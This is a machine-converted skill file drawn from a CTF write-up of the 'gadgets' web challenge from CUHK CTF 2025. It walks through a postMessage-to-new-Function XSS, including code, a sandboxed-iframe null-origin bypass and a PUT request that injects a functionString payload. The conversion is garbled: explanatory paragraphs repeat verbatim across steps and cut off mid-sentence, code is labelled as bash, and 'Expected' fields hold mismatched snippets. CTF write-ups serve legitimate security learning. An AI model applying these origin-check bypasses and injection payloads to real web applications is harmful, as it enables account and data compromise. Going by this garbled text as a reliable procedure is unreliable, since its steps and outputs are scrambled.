---
id: challenge-gadgets-d95eae
name: gadgets
description: Solved by: @siunam 6 solves / 499 points Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆
category: web
triggers: [gadgets, xss, cuhk ctf 2025]
tools: [burpsuite, python, file]
artifacts: [.log]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-4c9fc599b306
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# gadgets

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-4c9fc599b306.json` (`TECH-2BB2AB34C5052D45`)
**Source validation:** `imported`

## When to use

- gadgets
- xss
- CUHK CTF 2025

## Steps

### 1. Source Code Review

In this challenge, we can download a file: In this web application, it has 3 services: Service gadgets-frontend: Written in JavaScript with React.js library Service gadgets-backend: Written in JavaScript with Express.js web application framework Service gadgets-db: Latest version of PostgreSQL First off, where's the flag? What's our objective in this challenge? In backend/.env, we can see that the flag is in the environment variable FLAG: This environment variable is then used in function visit

```bash
FLAG="<REDACTED_FLAG>"
```

**Expected:** ┌[siunam@~/ctf/CUHK-CTF-2025/Web-Exploitation/gadgets]-[2025/10/03|21:44:45(HKT)] └> file 53_gadgets_f011e1e9f85f3cfb704072bc58cb1119.zip 53_gadgets_f011e1e9f85f3cfb704072bc58cb1119.zip: Zip archive data, at least v1.0 to extract, compression method=store ┌[siunam@~/ctf/CUHK-CTF-2025/Web-Exploitation/gadgets]-[2025/10/03|21:44:47(HKT)] └> unzip 53_gadgets_f011e1e9f85f3cfb704072bc58cb1119.zip Archive: 53_gadgets_f011e1e9f85f3cfb704072bc58cb1119.zip creating: public/ creating: public/frontend/ inf

### 2. Hunting For Client-Side Vulnerabilities!

In service gadgets-frontend, frontend/app/whiteboard/Whiteboard.tsx, it has the following useEffect hook. If event.data.executeFunction is not falsy, it'll create a new function object using new Function: Hmm... If we can control event.data.functionString, we can execute arbitrary JavaScript code! For example: To do this dynamic function creation, we can dive deeper into function handleMessages from frontend/app/utils.ts: In this function, it'll register a new event listener for event message, a

```bash
export default function Whiteboard() {
  [...]
  useEffect(() => {
    utils.functions.handleMessages((event) => {
      if (event.origin !== window.origin) return;
      const { data } = event;
      [...]
      if (data.executeFunction) {
        try {
          new Function(data.functionString)(...data.arguments);
        } catch (error) {
          console.error(error);
        }
      }
    });
    [...]
  }, []);
  [...]
}
```

### 3. Hunting For Client-Side Vulnerabilities! (command 2)

In service gadgets-frontend, frontend/app/whiteboard/Whiteboard.tsx, it has the following useEffect hook. If event.data.executeFunction is not falsy, it'll create a new function object using new Function: Hmm... If we can control event.data.functionString, we can execute arbitrary JavaScript code! For example: To do this dynamic function creation, we can dive deeper into function handleMessages from frontend/app/utils.ts: In this function, it'll register a new event listener for event message, a

```bash
new Function('console.log(origin)')('');
```

### 4. Hunting For Client-Side Vulnerabilities! (command 3)

In service gadgets-frontend, frontend/app/whiteboard/Whiteboard.tsx, it has the following useEffect hook. If event.data.executeFunction is not falsy, it'll create a new function object using new Function: Hmm... If we can control event.data.functionString, we can execute arbitrary JavaScript code! For example: To do this dynamic function creation, we can dive deeper into function handleMessages from frontend/app/utils.ts: In this function, it'll register a new event listener for event message, a

```bash
function handleMessages(
  handler: Parameters>[1],
) {
  window.addEventListener("message", handler);
}
```

### 5. `postMessage` 101

In modern days, if the application wants to send cross-site requests, the receiver is required to have CORS (Cross-Origin Resource Sharing) configured. For example, if site http://example.com wants to send a cross-site request to site http://foo.com and read its' response, site http://foo.com must have response header Access-Control-Allow-Origin with the value of http://example.com. Otherwise, site http://example.com can't read site http://foo.com's response. How about in JavaScript? Is cross-si

```bash
const script = document.createElement('script');
script.src = siteExampleSource;
document.body.append(script);
```

### 6. `postMessage` 101 (command 2)

In modern days, if the application wants to send cross-site requests, the receiver is required to have CORS (Cross-Origin Resource Sharing) configured. For example, if site http://example.com wants to send a cross-site request to site http://foo.com and read its' response, site http://foo.com must have response header Access-Control-Allow-Origin with the value of http://example.com. Otherwise, site http://example.com can't read site http://foo.com's response. How about in JavaScript? Is cross-si

```bash
window.addEventListener('message', (event) => {
    const script = document.createElement('script');
    script.src = event.data.siteExampleSource;
    document.body.append(script);
});
```

### 7. `postMessage` 101 (command 3)

In modern days, if the application wants to send cross-site requests, the receiver is required to have CORS (Cross-Origin Resource Sharing) configured. For example, if site http://example.com wants to send a cross-site request to site http://foo.com and read its' response, site http://foo.com must have response header Access-Control-Allow-Origin with the value of http://example.com. Otherwise, site http://example.com can't read site http://foo.com's response. How about in JavaScript? Is cross-si

```bash
const siteFooWindow = window.open('http://foo.com');
```

### 8. `postMessage` Exploitation: Opaque Origin

In the application, the message event handler will verify the sender's origin: In here, the sender's origin must be the current window's origin. Luckily, this can be bypassed via an opaque origin (null origin): https://book.jorianwoltjer.com/web/client-side/cross-site-scripting-xss/postmessage-exploitation#bypassing-window.origin-using-null-origin. If an element has attribute sandbox, and the value doesn't have allow-same-origin, the 's origin will be null. (https://html.spec.whatwg.org/multipag

```bash
export default function Whiteboard() {
  [...]
  useEffect(() => {
    utils.functions.handleMessages((event) => {
      if (event.origin !== window.origin) return;
      [...]
    });
    [...]
  }, []);
  [...]
}
```

**Expected:** Access to script at 'http://localhost:25053/assets/Whiteboard-CrPhtv-N.js' from origin 'null' has been blocked by CORS policy: No 'Access-Control-Allow-Origin' header is present on the requested resource. ... ; import * as route0 from "/assets/root-CFGmKD6S.js"; import * as route1 from "/assets/Whiteboard-CrPhtv-N.js"; window.__reactRouterManifest = { [...] "routes": { [...] "whiteboard/Whiteboard": { [...] "module": "/assets/Whiteboard-CrPhtv-N.js", "imports": [ "/assets/chunk-UH6JLGW7-BuU8Z2XH

### 9. `postMessage` Exploitation: Opaque Origin (command 2)

In the application, the message event handler will verify the sender's origin: In here, the sender's origin must be the current window's origin. Luckily, this can be bypassed via an opaque origin (null origin): https://book.jorianwoltjer.com/web/client-side/cross-site-scripting-xss/postmessage-exploitation#bypassing-window.origin-using-null-origin. If an element has attribute sandbox, and the value doesn't have allow-same-origin, the 's origin will be null. (https://html.spec.whatwg.org/multipag

```bash
const frame = document.createElement('iframe');
frame.sandbox = 'allow-scripts allow-popups allow-modals allow-top-navigation';

frame.srcdoc = `

const w = window.open('http://foo.com');

setTimeout(() => {
  w.postMessage({ 'siteExampleSource': 'http://example.com/main.js' }, '*');
}, 1000);

`;
document.body.appendChild(frame);
```

**Expected:** Access to script at 'http://localhost:25053/assets/Whiteboard-CrPhtv-N.js' from origin 'null' has been blocked by CORS policy: No 'Access-Control-Allow-Origin' header is present on the requested resource. ... ; import * as route0 from "/assets/root-CFGmKD6S.js"; import * as route1 from "/assets/Whiteboard-CrPhtv-N.js"; window.__reactRouterManifest = { [...] "routes": { [...] "whiteboard/Whiteboard": { [...] "module": "/assets/Whiteboard-CrPhtv-N.js", "imports": [ "/assets/chunk-UH6JLGW7-BuU8Z2XH

### 10. `postMessage` Exploitation: `postMessage` Gadget

Another way to exploit it is to find a function that will call postMessage method, and is able to control the message. Luckily, the application has such function in frontend/app/utils.ts: This sendToParent will send messages to the parent window if the current window is NOT the top window. This function is used in frontend/app/whiteboard/Whiteboard.tsx twice: Sadly, we can't control the message when the DOM is loaded. At the very beginning when we're poking around at the application, we can see

```bash
function sendToParent(payload: any) {
  if (window.top === window) return;
  window.parent.postMessage(payload);
}
```

**Expected:** import * as utils from "~/utils"; [...] function constructGadget(typeString: GadgetType, data: any): Gadget { let gadgetClass: any = utils; for (let str of typeString.split(".")) gadgetClass = gadgetClass[str]; return new gadgetClass(data); } ... PUT /board/3d75f548-b331-46ea-8687-e1a36b846d40 HTTP/1.1 Host: localhost:25054 Content-Type: application/json Content-Length: 131 {"content":{"anything":{"type":"functions.sendToParent","executeFunction":true,"functionString":"alert(origin)","arguments"

### 11. `postMessage` Exploitation: `postMessage` Gadget (command 2)

Another way to exploit it is to find a function that will call postMessage method, and is able to control the message. Luckily, the application has such function in frontend/app/utils.ts: This sendToParent will send messages to the parent window if the current window is NOT the top window. This function is used in frontend/app/whiteboard/Whiteboard.tsx twice: Sadly, we can't control the message when the DOM is loaded. At the very beginning when we're poking around at the application, we can see

```bash
export default function Whiteboard() {
  [...]
  useEffect(() => {
    [...]
    if (document.readyState === "complete")
      utils.functions.sendToParent({ pageLoaded: true });
    else
      window.addEventListener("load", () =>
        utils.functions.sendToParent({ pageLoaded: true }),
      );
    [...]
  }, []);
  [...]
}
```

**Expected:** import * as utils from "~/utils"; [...] function constructGadget(typeString: GadgetType, data: any): Gadget { let gadgetClass: any = utils; for (let str of typeString.split(".")) gadgetClass = gadgetClass[str]; return new gadgetClass(data); } ... PUT /board/3d75f548-b331-46ea-8687-e1a36b846d40 HTTP/1.1 Host: localhost:25054 Content-Type: application/json Content-Length: 131 {"content":{"anything":{"type":"functions.sendToParent","executeFunction":true,"functionString":"alert(origin)","arguments"

### 12. `postMessage` Exploitation: `postMessage` Gadget (command 3)

Another way to exploit it is to find a function that will call postMessage method, and is able to control the message. Luckily, the application has such function in frontend/app/utils.ts: This sendToParent will send messages to the parent window if the current window is NOT the top window. This function is used in frontend/app/whiteboard/Whiteboard.tsx twice: Sadly, we can't control the message when the DOM is loaded. At the very beginning when we're poking around at the application, we can see Documented artifact: { "content": { "e7c97b33-114c-4650-bb76-8e43c5db6e3c": { "id": "e7c97b33-114c-4650-bb76-8e43c5db6e3c", "type": "gadget.paragraph", "content": "New Gadget", "left": 693, "top": 631 } } }

**Expected:** import * as utils from "~/utils"; [...] function constructGadget(typeString: GadgetType, data: any): Gadget { let gadgetClass: any = utils; for (let str of typeString.split(".")) gadgetClass = gadgetClass[str]; return new gadgetClass(data); } ... PUT /board/3d75f548-b331-46ea-8687-e1a36b846d40 HTTP/1.1 Host: localhost:25054 Content-Type: application/json Content-Length: 131 {"content":{"anything":{"type":"functions.sendToParent","executeFunction":true,"functionString":"alert(origin)","arguments"

## Placeholders to review

`REDACTED_FLAG`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
